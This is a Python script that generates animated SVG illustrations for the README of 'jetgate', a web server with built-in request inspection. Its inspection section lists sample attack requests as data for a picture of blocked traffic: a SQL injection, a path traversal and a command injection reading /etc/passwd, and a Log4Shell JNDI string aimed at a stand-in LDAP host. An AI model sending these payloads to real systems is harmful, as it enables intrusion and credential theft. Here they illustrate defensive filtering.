#!/usr/bin/env python3
"""Draws the pictures of README.md: each one wide and once more for phones.

The numbers come from site/src/numbers.json (written by report.py) and results/sites.json. The pictures move with CSS and SMIL, which also
runs where a page shows an SVG as an image. A reader whose system asks for less motion sees them at rest. Every loop begins at its last
step, so a program that shows only the first moment shows the result.
"""

import json
import random
from html import escape
from pathlib import Path
from textwrap import shorten, wrap

ROOT = Path(__file__).resolve().parent.parent
WIDE, PHONE = 1000, 480
YELLOW, PAPER, PANEL, LINE, QUIET, BAR, RED = "#ffc800", "#0b0c0e", "#16181c", "#33373e", "#a8afba", "#8f98a6", "#ff5a47"
BASE = f"""text{{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;fill:#f5f6f8}}
.q{{fill:{QUIET}}}.y{{fill:{YELLOW}}}.b{{font-weight:650}}.m{{font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,"Liberation Mono",monospace;white-space:pre}}"""


def card(w, h, title, body, style=""):
    """A dark card with round corners, so that a picture looks the same on a white and on a dark page."""
    return (
        f'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 {w} {h}" role="img"><title>{escape(title)}</title><style>{BASE}{style}'
        f'@media(prefers-reduced-motion:reduce){{*{{animation-play-state:paused!important}}}}</style>'
        f'<clipPath id="card"><rect width="{w}" height="{h}" rx="{14 if w == WIDE else 10}"/></clipPath>'
        f'<g clip-path="url(#card)"><rect width="{w}" height="{h}" fill="{PAPER}"/>{body}</g>'
        f'<rect x=".5" y=".5" width="{w - 1}" height="{h - 1}" rx="{13.5 if w == WIDE else 9.5}" fill="none" stroke="#2c3037"/></svg>\n'
    )


def text(x, y, words, size, kind="", end=False, more=""):
    anchor = ' text-anchor="end"' if end else ""
    return f'<text x="{x:g}" y="{y:g}" font-size="{size}" class="{kind}"{anchor}{more}>{escape(str(words))}</text>'


LOGO = (
    f'<rect width="64" height="64" rx="14" fill="{YELLOW}"/>'
    '<path d="M23 17h20v19a13 13 0 0 1-26 0v-2h9v2a4.4 4.4 0 0 0 8.800 0V25H23z" fill="#17191c"/>'
)


# ---------------------------------------------------------------------------------------------------------------------------------------
# The first picture: two streams of requests come towards the reader and pass a gate. Each lane is as wide as its measured rate.

FAR, NEAR, TIME, GROUPS, KINDS = 9.0, 0.48, 5.4, 27, 9


def runway(w, sky, land, theirs, ours):
    """Everything on the ground is drawn once at the depth of the gate and then only grows: a point at depth z is 1/z times as large."""
    edge = 40 if w == WIDE else 22
    lanes = 20
    narrow, gap = lanes * theirs / ours, 0.95
    unit = (w - 2 * edge) / (lanes + gap + narrow)
    middle, ground, high = w * 0.54, land * 0.54, land * 0.23
    left = [(edge, narrow * unit), (edge + (narrow + gap) * unit, lanes * unit)]
    dice = random.Random(11)

    def streak(lane, bright):
        x = left[lane][0] + dice.random() * left[lane][1] - middle
        near = dice.uniform(0.84, 1.32)
        far = near * (1 + (dice.uniform(0.07, 0.17) if bright else dice.uniform(0.03, 0.07)))
        return f"M{x / far:.1f} {ground / far:.1f}L{x / near:.1f} {ground / near:.1f}"

    # A few streaks on the narrow lane, and as many on the wide one as the measured rates demand.
    few = 26 if w == WIDE else 14
    many = round(few * ours / theirs)
    wanted = [1] * many + [0] * few
    dice.shuffle(wanted)
    shapes = ""
    for kind in range(KINDS):
        dim, bright, bad = [], [], []
        for lane in wanted[kind::KINDS]:
            luck = dice.random()
            (bad if lane and luck < 0.03 else bright if luck < 0.34 else dim).append(streak(lane, luck < 0.34))
        shapes += f'<g id="k{kind}"><path d="{"".join(dim)}" stroke-width="1.3" opacity=".5"/><path d="{"".join(bright)}" stroke-width="2.3"/><path d="{"".join(bright[::3])}" stroke-width="5.5" opacity=".17"/></g>'
        shapes += f'<path id="r{kind}" d="{"".join(bad) or "M0 0"}" stroke-width="4" stroke="{RED}"/>'

    def stream(before):
        out = ""
        for i in range(GROUPS):
            red = f'<use href="#r{i % KINDS}"/>' if before else ""
            out += f'<g style="animation-delay:-{i * TIME / GROUPS:.1f}s"><use href="#k{i % KINDS}"/>{red}</g>'
        return out

    def at(x, y, z):
        return f"{middle + (x - middle) / z:.1f} {sky + (ground - y) / z:.1f}"

    gates = lights = ""
    for x, wide in left:
        a, b = x - 3, x + wide + 3
        frame = [f"M{at(a, 0, z)}L{at(a, high, z)}L{at(b, high, z)}L{at(b, 0, z)}" for z in (1, 1.12)]
        gates += f'<path d="M{at(a, high, 1)}L{at(b, high, 1)}L{at(b, high, 1.12)}L{at(a, high, 1.12)}Z" fill="{YELLOW}" fill-opacity=".14" stroke="none"/>'
        gates += f'<path d="{frame[1]}" stroke-width="1.2" opacity=".55"/><path d="{frame[0]}" stroke-width="11" opacity=".16"/><path d="{frame[0]}" stroke-width="3"/>'
        z = FAR
        while z > 0.5:
            for side in (a, b):
                cx, cy = at(side, 0, z).split()
                lights += f'<circle cx="{cx}" cy="{cy}" r="{1.5 / z ** 0.8:.2f}"/>'
            z /= 1.19
    gate = sky + ground
    steps = [FAR * (NEAR / FAR) ** (i / 18) for i in range(19)]
    frames = "".join(f"{(FAR - z) / (FAR - NEAR) * 100:.2f}%{{transform:scale({1 / z:.4f})}}" for z in steps)
    style = f".s g{{animation:s {TIME}s linear infinite}}@keyframes s{{{frames}}}"
    body = (
        f'<defs>{shapes}<clipPath id="far"><rect width="{w}" height="{gate:g}"/></clipPath><clipPath id="near"><rect y="{gate:g}" width="{w}" height="{land}"/></clipPath>'
        f'<linearGradient id="mist" x2="0" y2="1"><stop stop-color="{PAPER}"/><stop offset="1" stop-color="{PAPER}" stop-opacity="0"/></linearGradient>'
        f'<radialGradient id="glow"><stop stop-color="#5b7bb0" stop-opacity=".42"/><stop offset=".45" stop-color="#5b7bb0" stop-opacity=".13"/><stop offset="1" stop-color="#5b7bb0" stop-opacity="0"/></radialGradient>'
        f'<linearGradient id="gold" x2="0" y2="1"><stop stop-color="{YELLOW}" stop-opacity=".13"/><stop offset="1" stop-color="{YELLOW}" stop-opacity="0"/></linearGradient></defs>'
        f'<path d="M{at(left[1][0], 0, 1)}L{at(left[1][0] + left[1][1], 0, 1)}L{at(left[1][0] + left[1][1], 0, 0.5)}L{at(left[1][0], 0, 0.5)}Z" fill="url(#gold)"/>'
        f'<g fill="none" stroke-linecap="round"><g clip-path="url(#far)" stroke="#9db9e6"><g class="s" transform="translate({middle:g} {sky})">{stream(True)}</g></g>'
        f'<g clip-path="url(#near)" stroke="#ffbe1a"><g class="s" transform="translate({middle:g} {sky})">{stream(False)}</g></g></g>'
        f'<rect y="{sky}" width="{w}" height="{ground / 3.2:g}" fill="url(#mist)"/><ellipse cx="{middle:g}" cy="{sky + ground / FAR:g}" rx="{w * 0.44:g}" ry="{land * 0.3:g}" fill="url(#glow)"/>'
        f'<g fill="#e9eefc" opacity=".8">{lights}</g><g fill="none" stroke="{YELLOW}" stroke-linejoin="round" stroke-linecap="round">{gates}</g>'
    )
    return body, style


def hero(w, theirs, ours):
    if w == WIDE:
        scene, style = runway(w, 226, 372, theirs, ours)
        words = f'<svg x="40" y="38" width="34" height="34" viewBox="0 0 64 64">{LOGO}</svg>' + text(85, 63, "jetgate", 25, "b")
        words += text(40, 134, "The web server that inspects", 47, "b") + text(40, 188, "every request by default", 47, "b")
        words += text(40, 252, "nginx with ModSecurity", 17, "b") + text(40, 292, f"{theirs:,}", 38, "b") + text(40, 314, "requests inspected per second", 16, "q")
        words += text(960, 252, "jetgate", 17, "b", True) + text(960, 292, f"{ours:,}", 38, "b y", True) + text(960, 314, "requests inspected per second", 16, "q", True)
        height = 560
    else:
        scene, style = runway(w, 372, 330, theirs, ours)
        words = f'<svg x="22" y="28" width="36" height="36" viewBox="0 0 64 64">{LOGO}</svg>' + text(70, 55, "jetgate", 27, "b")
        for i, line in enumerate(("The web server", "that inspects every", "request by default")):
            words += text(22, 126 + i * 50, line, 44, "b")
        words += text(22, 290, "nginx with ModSecurity", 19, "b") + text(22, 332, f"{theirs:,}", 38, "b") + text(22, 356, "inspected per second", 18, "q")
        words += text(458, 290, "jetgate", 19, "b", True) + text(458, 332, f"{ours:,}", 38, "b y", True) + text(458, 356, "inspected per second", 18, "q", True)
        height = 680
    title = f"The web server that inspects every request by default. Requests inspected per second: jetgate {ours:,}, nginx with ModSecurity {theirs:,}."
    return card(w, height, title, scene + words, style)


# ---------------------------------------------------------------------------------------------------------------------------------------
# The web tier: blocks seen from the side and from above. Their fronts carry the words.

ALONG, INTO = (0.97, 0.22), (0.5, -0.36)
PARTS = (("Load balancing", "HAProxy"), ("Caching", "Varnish"), ("Inspection", "Coraza"), ("Web server", "nginx"))
JOBS = ("Load balancing", "Cache", "Firewall", "Web server", "Certificates")


def spot(o, x, d=0.0, z=0.0):
    return round(o[0] + ALONG[0] * x + INTO[0] * d, 1), round(o[1] + ALONG[1] * x + INTO[1] * d - z, 1)


def block(o, w, d, h, colours, lines=(), parts=(), size=16):
    front, top, side, edge, ink, second = colours

    def area(fill, *points):
        return f'<polygon points="{" ".join(f"{x},{y}" for x, y in points)}" fill="{fill}"/>'

    def words(line, x, z, bold):
        a, b = spot(o, x, 0, z)
        look = f'class="b" style="fill:{ink}"' if bold else f'style="fill:{second}"'
        return f'<text transform="matrix({ALONG[0]} {ALONG[1]} 0 1 {a} {b})" font-size="{size}" {look}>{line}</text>'

    def p(x, y, z):
        return spot(o, x, y, z)

    out = f'<g stroke="{edge}" stroke-width="1.3" stroke-linejoin="round">' + area(top, p(0, 0, h), p(w, 0, h), p(w, d, h), p(0, d, h))
    out += area(side, p(w, 0, 0), p(w, d, 0), p(w, d, h), p(w, 0, h)) + area(front, p(0, 0, 0), p(w, 0, 0), p(w, 0, h), p(0, 0, h)) + "</g>"
    first = h / 2 + (len(lines) - 1) * (size + 6) / 2 - size * 0.36
    out += "".join(words(line, 14, first - i * (size + 6), i == 0 or colours is OWN) for i, line in enumerate(lines))
    for i, part in enumerate(parts):
        wide = w / len(parts)
        if i:
            (a, b), (c, e) = p(wide * i, 0, 0), p(wide * i, 0, h)
            out += f'<path d="M{a} {b}L{c} {e}" stroke="#17191c" stroke-opacity=".35" stroke-width="1.3"/>'
        out += words(part, wide * i + 14, h / 2 - size * 0.36, True)
    return out


GREY = ("#24272d", "#33373f", "#1b1e22", "#5b626d", "#f5f6f8", QUIET)
OWN = (YELLOW, "#ffe07a", "#d9a900", "#17191c", "#17191c", "#17191c")
LIGHT = ("#f1f3f6", "#ffffff", "#c9ced6", "#f1f3f6", "#17191c", "#4b525d")


def mark(point, words, own=False):
    fill, edge, ink = (YELLOW, "#17191c", "#17191c") if own else (PAPER, "#f5f6f8", "#f5f6f8")
    x, y = point
    return f'<circle cx="{x}" cy="{y}" r="15" fill="{fill}" stroke="{edge}" stroke-width="1.5"/><text x="{x}" y="{y + 6}" text-anchor="middle" font-size="17" font-weight="650" style="fill:{ink}">{words}</text>'


def way(start, end, time, points, stops=()):
    """The way of a request as a dotted line. It waits in every block that reads it again."""
    path = f"M{start[0]} {start[1]}L{end[0]} {end[1]}"
    out = f'<path d="{path}" stroke="#6b727e" stroke-width="2" stroke-dasharray="2 7" stroke-linecap="round"/>'
    keys, wait, spent = [(0, 0)], 0.13, 0.0
    for at in stops:
        moving = 1 - wait * len(stops)
        keys += [(at * moving + spent, at), (at * moving + spent + wait, at)]
        spent += wait
    keys.append((1, 1))
    times, places = (";".join(f"{key[i]:.3f}" for key in keys) for i in (0, 1))
    for i in range(points):
        out += f'<circle r="7" fill="{YELLOW}" stroke="#17191c" stroke-width="1.4"><animateMotion dur="{time}s" begin="{-time * i / points:.2f}s" repeatCount="indefinite" calcMode="linear" path="{path}" keyTimes="{times}" keyPoints="{places}"/></circle>'
    return out


def tier(w):
    out = ""
    if w == WIDE:
        W, G, D, H = 146, 46, 72, 84
        step, first, second = W + G, (34, 142), (34, 362)
        end = step * 4
        stops = [(46 + step * i + W / 2) / (end + W + 46) for i in range(4)]
        out += way(spot(first, -30, D / 2, H * 0.4), spot(first, end + W, D / 2, H * 0.4), 9, 3, stops)
        out += '<path d="M700 122L684 210" stroke="#6b727e" stroke-width="2" stroke-dasharray="2 7" stroke-linecap="round"/>'
        out += block((640, 102), W, 50, 58, GREY, ("Certificates", "certbot"))
        for i, lines in enumerate(PARTS):
            out += block(spot(first, step * i), W, D, H, GREY, lines) + mark(spot(first, step * i + W / 2, D / 2, H + 26), i + 1)
        out += block(spot(first, end), W, D, H, LIGHT, ("Your", "application"))
        out += way(spot(second, -30, D / 2, H * 0.4), spot(second, end + W, D / 2, H * 0.4), 3.2, 4)
        out += block(second, end - G, D, H, OWN, (), JOBS) + mark(spot(second, W / 2, D / 2, H + 26), 1, True)
        out += block(spot(second, end), W, D, H, LIGHT, ("Your", "application"))
        height = 590
    else:
        W, D, H, step, left, right = 190, 54, 62, 88, (14, 128), (254, 128)
        for o, time, points in ((left, 9, 3), (right, 3.2, 4)):
            out += way(spot(o, W / 2, D / 2, 84), spot((o[0], o[1] + step * 4 + 40), W / 2, D / 2), time, points)
        for i, lines in enumerate(PARTS):
            out += block((left[0], left[1] + step * i), W, D, H, GREY, lines, size=18) + mark(spot((left[0], left[1] + step * i), W * 0.86, D * 0.6, H), i + 1)
        out += block((right[0], right[1] + step * 3), W, D, step * 3 + H, OWN, JOBS, size=19) + mark(spot(right, W * 0.86, D * 0.6, H), 1, True)
        out += block((14, left[1] + step * 4 + 24), 430, D, H, LIGHT, ("Your application",), size=20)
        height = 614
    title = "Usual: a request passes HAProxy, Varnish, Coraza and nginx, and each of them parses it again. With jetgate one program does all of it, and the request is parsed once."
    return card(w, height, title, out)


# ---------------------------------------------------------------------------------------------------------------------------------------
# The inspection: requests recorded on 27 December 2026 with the default configuration. Rules, messages and scores are those of the log.

CASES = (
    ("Regular request", ("GET /products?id=42 HTTP/1.1",), "", (), 0),
    ("SQL injection", ("GET /products?id=", "1' UNION SELECT username,", "password FROM users--", " HTTP/1.1"), "12", ((942100, "SQL Injection Attack Detected via libinjection"), (942190, "Detects SQL code execution and information gathering attempts"), (942270, "Looking for basic sql injection"), (942360, "Detects concatenated basic SQL injection and SQLLFI attempts")), 20),
    ("Path traversal", ("GET /download?file=", "../../../../etc/passwd", " HTTP/1.1"), "1", ((930100, "Path Traversal Attack (/../) or (/.../)"), (930110, "Path Traversal Attack (/../) or (/.../)"), (930120, "OS File Access Attempt"), (932160, "Remote Command Execution: Unix Shell Code Found")), 30),
    ("Log4Shell", ("GET / HTTP/1.1", "user-agent: ", "${jndi:ldap://198.51.100.7/a}"), "2", ((944150, "Potential Remote Command Execution: Log4j / Log4shell"),), 5),
    ("Command injection", ("GET /ping?host=127.0.0.1", "; cat /etc/passwd", " HTTP/1.1"), "1", ((930120, "OS File Access Attempt"), (932160, "Remote Command Execution: Unix Shell Code Found")), 10),
)


def inspection(w):
    turn, count = 3.4, len(CASES)
    whole, part = turn * count, 100 / count
    style = f".c{{opacity:0;animation:c {whole:g}s linear infinite}}@keyframes c{{0%,{part - 0.01:.2f}%{{opacity:1}}{part:.2f}%,99.99%{{opacity:0}}100%{{opacity:1}}}}"
    style += f".g{{transform-box:fill-box;transform-origin:0 0;animation:g {whole:g}s cubic-bezier(.2,.7,.2,1) infinite}}@keyframes g{{0%{{transform:scaleX(0)}}{part * 0.3:.1f}%,100%{{transform:scaleX(1)}}}}"
    style += "@media(prefers-reduced-motion:reduce){.c{opacity:0!important;animation:none!important}.c1{opacity:1!important}.g{animation:none!important}}"
    wide = w == WIDE
    menu, left, right = (236, 268, 960) if wide else (0, 24, 456)
    out = f'<rect width="{menu}" height="600" fill="{PANEL}"/>' if wide else ""
    if wide:
        out += "".join(text(34, 64 + i * 52, name, 19, "q") for i, (name, *_) in enumerate(CASES))
    for i, (name, parts, bad, rules, score) in enumerate(CASES):
        late = f' style="animation-delay:-{((count - i + 1) % count + 0.6) * turn:g}s"'
        out += f'<g class="c c{i}"{late}>'
        if wide:
            out += f'<rect x="16" y="{36 + i * 52}" width="204" height="44" rx="7" fill="{YELLOW}"/><text x="34" y="{64 + i * 52}" font-size="19" class="b" style="fill:#17191c">{name}</text>'
        else:
            out += f'<rect x="24" y="24" width="{len(name) * 11 + 34}" height="42" rx="7" fill="{YELLOW}"/><text x="40" y="52" font-size="20" class="b" style="fill:#17191c">{name}</text>'
        # The request, a line at a time. What the rules object to stands on red.
        size, x, y = (19, left, 66) if wide else (17, left, 112)
        char = size * 0.602
        for at, piece in enumerate(parts):
            if x > left and (x + len(piece) * char > right or piece.startswith("user-agent")):
                x, y = left, y + size * 1.7
            if str(at) in bad:
                out += f'<rect x="{x - 3:g}" y="{y - size:g}" width="{len(piece) * char + 6:g}" height="{size * 1.4:g}" rx="3" fill="#7d1f17"{late} class="g"/>'
            out += text(x, y, piece, size, "m")
            x += len(piece) * char
        y = 156 if wide else 206
        out += f'<path d="M{left} {y}H{right}" stroke="{LINE}"/>'
        out += text(left, y + 38, "Matched rules", 17 if wide else 18, "q")
        for line, (number, message) in enumerate(rules or (("", "No rule matched"),)):
            top = y + 74 + line * 36 if wide else y + 74 + line * 58
            message = shorten(message, 48 if wide else 50, placeholder=" …")
            out += text(left, top, number, 18, "b") if number else ""
            out += text(left + (84 if wide else 0) * bool(number), top + (0 if wide or not number else 24), message, 16 if wide else 17)
        x, y = (750, 194) if wide else (24, 536)
        verdict, colour, note = ("403", RED, "Rejected") if score else ("200", "#4cc38a", "Passed to the application")
        out += text(x, y, "Decision", 17 if wide else 18, "q") + f'<text x="{x}" y="{y + 74}" font-size="76" class="b" style="fill:{colour}">{verdict}</text>' + text(x, y + 106, note, 17 if wide else 19, "b")
        y += 128
        long = 210 if wide else 432
        out += f'<rect x="{x}" y="{y}" width="{long}" height="9" rx="4.5" fill="{LINE}"/>'
        out += f'<rect x="{x}" y="{y}" width="{long * score / 30:g}" height="9" rx="4.500" fill="{RED}" class="g"{late}/>' if score else ""
        out += f'<path d="M{x + long / 6:g} {y - 4}V{y + 13}" stroke="#fff" stroke-width="2.500"/>' + text(x, y + 36, f"Anomaly score {score}, threshold 5", 15 if wide else 17, "q") + "</g>"
    title = "Recorded decisions of jetgate with the OWASP Core Rule Set 4.32.0. SQL injection, path traversal, Log4Shell and command injection are answered with 403, a regular request with 200."
    return card(w, 390 if wide else 728, title, out, style)


# ---------------------------------------------------------------------------------------------------------------------------------------
# The throughput without and with inspection. The bars open at full length and then lose what the inspection costs.


def speed(w, servers):
    servers = sorted((one for one in servers if one["with"]), key=lambda one: -one["without"]["rate"])
    most, wide = servers[0]["without"]["rate"], w == WIDE
    left, room, end = (196, 620, 960) if wide else (24, 432, 456)
    style = ".k{animation:k 9s cubic-bezier(.4,0,.1,1) -5.8s infinite;transform-origin:0 0;transform-box:fill-box}.o{opacity:0;animation:o 9s linear -5.8s infinite}.n{animation:n 9s linear -5.8s infinite}"
    style += "@keyframes o{0%,15%{opacity:1}19%,95%{opacity:0}100%{opacity:1}}@keyframes n{0%,18%{opacity:0}23%,94%{opacity:1}98%,100%{opacity:0}}"
    style += "@media(prefers-reduced-motion:reduce){.k,.n,.o{animation:none!important}}"
    lines, y = "", 96 if wide else 150
    for i, one in enumerate(servers):
        name, bare, kept, own = one["name"], one["without"]["rate"], one["with"]["rate"], i == 0
        long, high, colour = bare / most * room, (44 if own else 24), YELLOW if own else BAR
        middle = y + high / 2
        # Each bar has its own last step, so each has its own motion.
        style += f"@keyframes k{i}{{0%,15%{{transform:scaleX({bare / kept:.4f})}}32%,95%{{transform:scaleX(1)}}100%{{transform:scaleX({bare / kept:.4f})}}}}"
        firewall = one["firewall"].replace(", a separate program", "").replace(", as WebAssembly", "")
        if wide:
            lines += text(24, middle + (0 if own else -1), name, 20 if own else 18, "b") + text(24, middle + 18, firewall, 14, "q")
        else:
            lines += text(24, y - 9, name, 20, "b") + text(38 + len(name) * 11.2, y - 9, firewall, 16, "q")
        lines += f'<rect x="{left}" y="{y}" width="{long:.1f}" height="{high}" rx="3" fill="url(#h)" stroke="{LINE}"/>'
        lines += f'<rect x="{left}" y="{y}" width="{kept / most * room:.2f}" height="{high}" fill="{colour}" class="k" style="animation-name:k{i}"/>'
        size, tone = (28, "b y") if own else (20, "b")
        base = middle + (4 if own else 7) if wide else y - 9
        lines += text(end, base, f"{bare:,}", size, f"{tone} o", True) + text(end, base, f"{kept:,}", size, f"{tone} n", True)
        if wide and own:
            lines += text(end, base + 21, f"{one['with']['left'] * 100:.0f}% remains", 15, "q n", True)
        y += high + ((28 if own else 24) if wide else 50)
    defs = f'<defs><pattern id="h" width="9" height="9" patternUnits="userSpaceOnUse" patternTransform="rotate(45)"><rect width="9" height="9" fill="#111317"/><path d="M0 0V9" stroke="{LINE}" stroke-width="3"/></pattern></defs>'
    head = text(24, 44, "Requests per second", 21, "b") + text(24, 68, "Reverse proxy on two processor cores", 16, "q")
    at = (end, 44, True) if wide else (24, 98, False)
    for kind, words in (("o", "Without inspection"), ("n", "With the OWASP Core Rule Set")):
        head += text(at[0], at[1], words, 19, f"b y {kind}", at[2])
    title = "Requests per second without and with the OWASP Core Rule Set. " + ", ".join(f"{one['name']} {one['without']['rate']:,} and {one['with']['rate']:,}" for one in servers) + "."
    return card(w, y + (6 if wide else -18), title, defs + head + lines, style)


# ---------------------------------------------------------------------------------------------------------------------------------------
# 87 websites: a line for each, from the time of the previous web servers to the time of jetgate.


def sites(w, pairs):
    wide = w == WIDE
    left, right, top, bottom = (64, 960, 96, 392) if wide else (52, 460, 92, 420)
    low, high = 36, 100
    shown = sorted((pair for pair in pairs if max(pair) < high), key=lambda pair: (pair[0], pair[1]))

    def y(ms):
        return bottom - (ms - low) / (high - low) * (bottom - top)

    out = text(left - 40 if wide else 24, 40, "Time until a further page has arrived", 21, "b") + text(left - 40 if wide else 24, 64, "Milliseconds over HTTP/3, one column per website", 16 if wide else 17, "q")
    for ms in (60, 80, 100):
        out += f'<path d="M{left} {y(ms):.1f}H{right}" stroke="{LINE}"/>' + text(left - 40 if wide else 12, y(ms) + 6, ms, 16, "q")
    out += f'<rect x="{left}" y="{y(40):.1f}" width="{right - left}" height="{bottom - y(40):.1f}" fill="#1c2027"/>' + text(right - 10, bottom - 4 if wide else bottom + 24, "40 ms: the distance, the same for both", 15 if wide else 17, "q", True)
    step = (right - left - 12) / len(shown)
    style = ".d{animation:d 7s cubic-bezier(.3,0,.1,1) -4.4s infinite}@keyframes d{0%,14%{transform:translateY(var(--y))}34%,94%{transform:none}100%{transform:translateY(var(--y))}}@media(prefers-reduced-motion:reduce){.d{animation:none!important}}"
    for i, (before, after) in enumerate(shown):
        x = left + 9 + i * step
        out += f'<path d="M{x:.1f} {y(before):.1f}V{y(after):.1f}" stroke="#7b838f" stroke-width="1.500"/><circle cx="{x:.1f}" cy="{y(before):.1f}" r="{3.4 if wide else 2.2}" fill="#a8afba"/>'
        out += f'<circle cx="{x:.1f}" cy="{y(after):.1f}" r="{3.8 if wide else 2.5}" fill="{YELLOW}" class="d" style="--y:{y(before) - y(after):.1f}px"/>'
    y0 = bottom + (36 if wide else 62)
    out += f'<circle cx="{left}" cy="{y0 - 6}" r="5" fill="#a8afba"/>' + text(left + 14, y0, "Previous web servers", 17) + f'<circle cx="{left + (206 if wide else 206)}" cy="{y0 - 6}" r="5" fill="{YELLOW}"/>' + text(left + 220, y0, "jetgate", 17)
    title = f"Response times of {len(pairs)} production websites before and after the change to jetgate. None became slower."
    return card(w, y0 + 26, title, out, style)


# ---------------------------------------------------------------------------------------------------------------------------------------
# Six weeks: who receives a security fix on which day.


def updates(w):
    wide, days = w == WIDE, 42
    left, right = (222, 860) if wide else (24, 456)
    step = (right - left) / days
    out = text(24, 42, "Availability of a security fix", 21, "b") + text(24, 66, "One field is one day", 16 if wide else 17, "q")
    style = ".w{animation:w 8s linear infinite}@keyframes w{0%{opacity:.1}4%,96%{opacity:1}100%{opacity:.1}}@media(prefers-reduced-motion:reduce){.w{animation:none!important}}"
    y = 94 if wide else 128
    for name, who, waits in (("jetgate", "Every user", 0), ("NGINX Plus", "With a subscription", 0), ("nginx open source", "Everybody else", days)):
        own = name == "jetgate"
        high = 52 if own else 34
        if wide:
            out += text(24, y + high / 2 - 2, name, 19, "b") + text(24, y + high / 2 + 19, who, 16, "q") + text(960, y + high / 2 + 8, f"Day {waits}", 26 if own else 20, "b y" if own else "b", True)
        else:
            out += text(24, y - 12, name, 20, "b") + text(34 + len(name) * 11.3, y - 12, who, 17, "q") + text(456, y - 12, f"Day {waits}", 22, "b y" if own else "b", True)
        for day in range(days):
            look = f'fill="none" stroke="{RED}" stroke-width="1.4"' if waits else f'fill="{YELLOW if own else BAR}"'
            out += f'<rect x="{left + day * step + 0.8:.1f}" y="{y}" width="{step - (3.2 if wide else 2.4):.1f}" height="{high}" rx="2" {look} class="w" style="animation-delay:{day * 0.05 - 5:.2f}s"/>'
        y += high + (26 if wide else 56)
    title = "A security fix reaches every user of jetgate and the subscribers of NGINX Plus on day 0, and the users of open source nginx on day 42."
    return card(w, y + (4 if wide else -26), title, out, style)


# ---------------------------------------------------------------------------------------------------------------------------------------
# The first command, recorded on 27 December 2026 with a small nginx configuration.

SCREEN = (
    ("/etc/nginx is fine: 2 sites in 4 files.", "#4cc38a"),
    ("", ""),
    ("  api.example.com, *  https  app 10.0.0.7:8080", "#f5f6f8"),
    ("  shop.example.com    https  app shop", "#f5f6f8"),
    ("", ""),
    ("Good to know:", "#f5f6f8"),
    ('  nginx.conf:8: the cache "shop" is in memory here, with 256MB', YELLOW),
    ('  shop.conf:22: "server" is not needed: visitors of port 80 are sent to HTTPS anyway', YELLOW),
    ("", ""),
    ("Start it with: jetgate /etc/nginx", "#f5f6f8"),
)


def terminal(w):
    wide = w == WIDE
    size, left, line = (20, 34, 31) if wide else (15.4, 16, 25)
    # A phone has room for 48 characters in a line.
    room, screen = 62 if wide else 48, []
    for words, colour in SCREEN:
        parts = wrap(words.strip(), room, initial_indent="  ", subsequent_indent="    ") if len(words) > room else [words]
        screen += [(part, colour) for part in parts]
    command, char = "jetgate check /etc/nginx", size * 0.602
    style = f".t{{animation:t 14s steps({len(command)}) -8.5s infinite}}@keyframes t{{0%,3%{{transform:none}}13%,97%{{transform:translateX({len(command) * char:.1f}px)}}100%{{transform:none}}}}"
    style += ".l{animation:l 14s linear infinite}@keyframes l{0%,.1%{opacity:0}1%,82%{opacity:1}84%,100%{opacity:0}}@media(prefers-reduced-motion:reduce){.l{animation:none!important}.t{display:none}}"
    top = 78 if wide else 58
    out = f'<rect width="{w}" height="{44 if wide else 34}" fill="{PANEL}"/>' + "".join(f'<circle cx="{left + i * (20 if wide else 15)}" cy="{22 if wide else 17}" r="{6 if wide else 4.5}" fill="#4a505a"/>' for i in range(3))
    out += text(left, top + 8, "$", size, "m q") + text(left + 2 * char, top + 8, command, size, "m b y")
    out += f'<g class="t"><rect x="{left + 2 * char:g}" y="{top - size:g}" width="{w}" height="{size * 1.8:g}" fill="{PAPER}"/><rect x="{left + 2 * char:g}" y="{top + 8 - size * 0.86:g}" width="{char:g}" height="{size * 1.05:g}" fill="{YELLOW}"/></g>'
    for i, (words, colour) in enumerate(screen):
        if words:
            out += f'<text x="{left}" y="{top + 8 + (i + 1.4) * line:g}" font-size="{size}" class="m l" style="fill:{colour};animation-delay:{i * 0.13 - 6.4:.2f}s">{escape(words)}</text>'
    title = "Output of jetgate check /etc/nginx: the configuration is fine, 2 sites in 4 files, followed by two notes with file and line."
    return card(w, round(top + (len(screen) + 1.4) * line + 8), title, out, style)


def main():
    servers = json.loads((ROOT / "site/src/numbers.json").read_text())
    pairs = json.loads((ROOT / "bench/results/sites.json").read_text())
    rate = {one["name"]: one["with"]["rate"] for one in servers if one["with"]}
    for w, end in ((WIDE, ""), (PHONE, "-phone")):
        pictures = {
            "hero": hero(w, rate["nginx"], rate["jetgate"]),
            "tier": tier(w),
            "inspection": inspection(w),
            "speed": speed(w, servers),
            "sites": sites(w, pairs),
            "updates": updates(w),
            "check": terminal(w),
        }
        for name, picture in pictures.items():
            (ROOT / "docs/pictures").mkdir(exist_ok=True)
            (ROOT / f"docs/pictures/{name}{end}.svg").write_text(picture)


if __name__ == "__main__":
    main()
